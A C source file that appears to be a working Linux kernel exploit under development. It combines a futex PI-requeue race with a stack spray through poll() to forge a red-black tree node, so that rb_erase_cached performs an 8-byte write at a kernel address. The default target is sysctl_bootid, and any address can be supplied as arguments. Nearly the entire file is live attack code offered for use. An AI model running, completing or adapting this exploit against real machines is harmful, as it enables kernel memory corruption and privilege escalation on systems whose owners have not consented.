/* Turn the confirmed rb_erase_cached reach into a controlled write.
 *
 * CONFIRMED (work/logs/te2.log): after SCHED_FIFO on T, the chain walk enters
 * the requeue path and executes
 *      ldr x0, [x24, #56]        ; x24 = *(node+0x10) = node->rb_left
 * with x24 taken straight from OUR stamped node.  Making rb_left NULL faults
 * at 0x38; pointing it at a real address continues the erase.
 *
 * PLAN
 *   node->__rb_parent_color (+0x00) = A   (must NOT equal (ulong)node)
 *   node->rb_right          (+0x08) = B
 *   node->rb_left           (+0x10) = C
 *
 * rb_erase_cached on a node with one child performs
 *      parent->rb_right = child          <- write of `child` to A+0x8
 *      child->__rb_parent_color = parent
 * so with A pointing just below a readable/writable kernel object we get an
 * 8-byte write.  This run uses A = sysctl_bootid-8 and C = 0 so the write
 * lands on a harmless, readable location and we can confirm survival + that
 * the value changed.
 */
#define _GNU_SOURCE
#include <errno.h>
#include <linux/futex.h>
#include <poll.h>
#include <pthread.h>
#include <sched.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/mman.h>
#include <sys/syscall.h>
#include <time.h>
#include <unistd.h>

#include "kres.h"

#ifndef SCHED_NORMAL
#define SCHED_NORMAL 0
#endif

static long futex6(uint32_t *u, int op, uint32_t v, void *t, uint32_t *u2, uint32_t v3)
{ return syscall(__NR_futex, u, op, v, t, u2, v3); }

static uint32_t *inner, *park, *target;
static volatile int g_tid, g_ready, g_back, g_release;
static uint64_t g_pc, g_right, g_left;

static void *thread_T(void *p)
{
    (void)p;
    g_tid = (int)syscall(__NR_gettid);
    *inner = 0;
    futex6(inner, FUTEX_LOCK_PI, 0, NULL, NULL, 0);
    g_ready = 1;

    struct timespec ts;
    clock_gettime(CLOCK_REALTIME, &ts);
    ts.tv_sec += 1;
    futex6(park, FUTEX_WAIT_REQUEUE_PI | FUTEX_CLOCK_REALTIME, 0, &ts, target, 0);
    g_back = 1;

    struct pollfd fds[30];
    memset(fds, 0, sizeof fds);
    uint8_t *b = (uint8_t *)fds;
    *(uint64_t *)(b + 0xc8) = g_pc;      /* tree_entry.__rb_parent_color */
    *(uint64_t *)(b + 0xd0) = g_right;   /* tree_entry.rb_right */
    *(uint64_t *)(b + 0xd8) = g_left;    /* tree_entry.rb_left  */
    poll(fds, 30, 0);

    while (!g_release)
        __asm__ __volatile__("yield" ::: "memory");
    return NULL;
}

static void *owner(void *p)
{
    (void)p;
    *target = 0;
    futex6(target, FUTEX_LOCK_PI, 0, NULL, NULL, 0);
    usleep(20000);
    futex6(inner, FUTEX_LOCK_PI, 0, NULL, NULL, 0);
    return NULL;
}

int main(int argc, char **argv)
{
    setvbuf(stdout, NULL, _IONBF, 0);
    kres_init();
    uint64_t base = kres_sym("sysctl_bootid");
    if (!base) { printf("[w] no sysctl_bootid\n"); return 1; }

    uint64_t A = base - 8;                 /* write lands at A+8 = base */
    g_pc    = A;
    g_right = 0;
    g_left  = 0;
    if (argc > 3) {
        g_pc    = strtoull(argv[1], NULL, 0);
        g_right = strtoull(argv[2], NULL, 0);
        g_left  = strtoull(argv[3], NULL, 0);
    }

    void *pg = mmap(NULL, 4096, PROT_READ|PROT_WRITE, MAP_SHARED|MAP_ANONYMOUS, -1, 0);
    inner = pg; park = inner + 1; target = inner + 2;
    printf("[w] A=%#llx right=%#llx left=%#llx (A+8 = %#llx)\n",
           (unsigned long long)g_pc, (unsigned long long)g_right,
           (unsigned long long)g_left, (unsigned long long)(g_pc + 8));

    pthread_t t, o;
    pthread_create(&t, NULL, thread_T, NULL);
    while (!g_ready) sched_yield();
    pthread_create(&o, NULL, owner, NULL);
    usleep(40000);

    long r = futex6(park, FUTEX_CMP_REQUEUE_PI, 1, (void *)1, target, *park);
    printf("[w] requeue=%ld errno=%d\n", r, errno);
    for (int i = 0; i < 400 && !g_back; i++)
        usleep(5000);

    struct sched_param sp = { .sched_priority = 10 };
    sched_setscheduler(g_tid, SCHED_FIFO, &sp);

    struct { uint32_t size, pol; uint64_t fl; int32_t nice; uint32_t prio;
             uint64_t rt, dl, per; } a;
    memset(&a, 0, sizeof a);
    a.size = sizeof a; a.pol = SCHED_NORMAL; a.nice = 19;
    syscall(__NR_sched_setattr, g_tid, &a, 0);
    printf("[w] SURVIVED\n");
    fflush(stdout);
    g_release = 1;
    return 0;
}
